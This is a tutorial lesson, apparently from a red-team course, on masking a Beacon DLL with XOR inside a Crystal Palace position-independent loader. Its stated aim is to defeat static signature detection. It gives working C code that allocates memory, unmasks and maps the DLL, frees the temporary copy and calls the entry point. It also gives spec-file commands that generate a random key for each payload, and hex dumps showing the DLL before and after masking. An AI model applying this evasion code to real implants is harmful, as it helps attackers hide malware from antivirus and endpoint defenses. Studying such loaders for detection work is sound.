# Resource Masking

The obfuscation options described in the previous lesson are only applicable to the PIC loader, but not the DLL.  This effectively means that we have an optimized and obfuscated PIC loader, that's appended to what is blatantly a DLL.

![image](image removed)

This can be confirmed by inspecting the final PIC using a tool like `xxd`.

```
00001310: 0000 0000 0000 0000 0000 0000 004d 5a00  .............MZ.
00001320: 0003 0000 0004 0000 00ff ff00 00b8 0000  ................
00001330: 0000 0000 0040 0000 0000 0000 0000 0000  .....@..........
00001340: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00001350: 0000 0000 0000 0000 0008 0100 000e 1fba  ................
00001360: 0e00 b409 cd21 b801 4ccd 2154 6869 7320  .....!..L.!This
00001370: 7072 6f67 7261 6d20 6361 6e6e 6f74 2062  program cannot b
00001380: 6520 7275 6e20 696e 2044 4f53 206d 6f64  e run in DOS mod
00001390: 652e 0d0d 0a24 0000 0000 0000 0074 a5a3  e....$.......t..
000013a0: 1130 c4cd 4230 c4cd 4230 c4cd 4256 2a03  .0..B0..B0..BV*.
000013b0: 4231 c4cd 4213 2b1f 42a8 c4cd 42ae 640a  B1..B.+.B...B.d.
000013c0: 4231 c4cd 42c1 0202 4219 c4cd 42c1 0203  B1..B...B...B...
000013d0: 42b5 c4cd 42c1 0200 423a c4cd 4239 bc5e  B...B...B:..B9.^
000013e0: 423b c4cd 4230 c4cc 42ef c4cd 4213 2b03  B;..B0..B...B.+.
000013f0: 4272 c4cd 4256 2a00 4232 c4cd 4256 2a01  Br..BV*.B2..BV*.
00001400: 4231 c4cd 4252 6963 6830 c4cd 4200 0000  B1..BRich0..B...
```

Any payload that's dropped to disk could be susceptible to detection just from static signatures that target the Beacon DLL.  Fortunately, Crystal Palace provide some options for obfuscating the DLL before it gets appended to the loader.  This can be via XOR or RC4.  In this lesson, I'll demonstrate the use of XOR.

## Loader

Let's start by adding the necessary bits to the loader.  The first thing to add is a new section that will hold a length-prepended XOR key.  We'll also change the spec file to prepend the length of the obfuscated DLL too.

```c
char _DLL_   [0] __attribute__ ( ( section ( "dll"   ) ) );
char _MASK_  [0] __attribute__ ( ( section ( "mask"  ) ) );
```

To help parse length-prepended data, use a struct like the following:

```c
typedef struct {
    int  len;
    char value[];
} RESOURCE;
```

That allows us to cast `_DLL_` and `_MASK_` like this:

```c
RESOURCE * masked_dll = ( RESOURCE * ) GETRESOURCE ( _DLL_ );
RESOURCE * mask_key   = ( RESOURCE * ) GETRESOURCE ( _MASK_ );
```

We also need to add a DFR entry for VirtualFree.

```
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$VirtualFree ( LPVOID, SIZE_T, DWORD );
```

All we do now is allocate a temporary memory region to store the unmasked copy, which we free just prior to calling the DLLs entry point.

```c
/* allocate some temporary memory */
char * dll_src = KERNEL32$VirtualAlloc ( NULL, masked_dll->len, MEM_COMMIT | MEM_RESERVE | MEM_TOP_DOWN, PAGE_READWRITE );

/* unmask and copy it into memory */
for ( int i = 0; i < masked_dll->len; i++ ) {
    dll_src [ i ] = masked_dll->value [ i ] ^ mask_key->value [ i % mask_key->len ];
}

/* now parse the unmasked copy */
DLLDATA dll_data;
ParseDLL ( dll_src, &dll_data );

/* allocate new memory beacon */
char * dll_dst = KERNEL32$VirtualAlloc ( NULL, SizeOfDLL ( &dll_data ), MEM_COMMIT | MEM_RESERVE | MEM_TOP_DOWN, PAGE_READWRITE );

... etc ...

/* get the DLLs entry point */
DLLMAIN_FUNC entry_point = EntryPoint ( &dll_data, dll_dst );

/* free the unmasked copy */
KERNEL32$VirtualFree ( dll_src, 0, MEM_RELEASE );

/* call entry point */
entry_point ( ( HINSTANCE ) dll_dst, DLL_PROCESS_ATTACH, NULL );
entry_point ( ( HINSTANCE ) ( char * ) go, 0x4, NULL );
```

## Specification file

We can use the `generate` command in the spec file to generate random bytes of the given length, and assign it to the variable `$KEY`.  This allows us to have a unique key per generated payload.  The key is then used to mask the DLL using the `xor` command.

```bash
generate $KEY 128  # generate a random 128-byte key and assign it to the $KEY variable

push $DLL
	xor $KEY    # xor the dll with the key
	preplen     # prepend its length
	link "dll"  # link it to the "dll" section

push $KEY
	preplen      # prepend the key's length
	link "mask"  # link it to the "mask" section
```

Now, the DLL is obfuscated at the end of the loader.

```
00001310: 951a 0503 47cf ee60 0a4b 9380 5eb0 ab46  ....G..`.K..^..F
00001320: 2885 5fc1 2b71 a2ae 67e9 b68c 5056 ea9b  (._.+q..g...PV..
00001330: e700 d8b0 8379 841e bd57 273a 8889 9090  .....y...W':....
00001340: ed9f b5c6 2aff 9133 8b77 f143 2edd 0680  ....*..3.w.C....
00001350: e6d3 74bd a483 c07c 4f67 e2a9 9fae 91ac  ..t....|Og......
00001360: 04fe cb10 7ef2 bbc9 be5c 6bfa fa15 b6e0  ....~....\k.....
00001370: 12fb 3f88 f4d0 a679 66c8 7ca7 fefa 09df  ..?....yf.|.....
00001380: 8366 ac1c f6fc c308 5b88 63bf ce84 88cd  .f......[.c.....
00001390: 6da9 251e 21a0 5806 7502 b4e8 447b b061  m.%.!.X.u...D{.a
000013a0: de3d 04a6 446b 0a67 9995 3731 cbe9 12d7  .=..Dk.g..71....
000013b0: 72b1 64cc 02c7 7467 f47a 9f07 8f9f a392  r.d...tg.z......
000013c0: cacb ebf3 3452 eb5d 5b90 33f4 ff7d 1031  ....4R.][.3..}.1
000013d0: f15b ac99 916f 9f39 478d 05a4 80fa e1d2  .[...o.9G.......
000013e0: 30ed 4e9a c8f7 cd6e a65e 1915 4a58 4070  0.N....n.^..JX@p
000013f0: 80fe b500 b2f3 4416 6bb2 f666 b683 eb17  ......D.k..f....
00001400: 9c67 073a 577b 137d 9a8b 97ff 41a9 6add  .g.:W{.}....A.j.
```
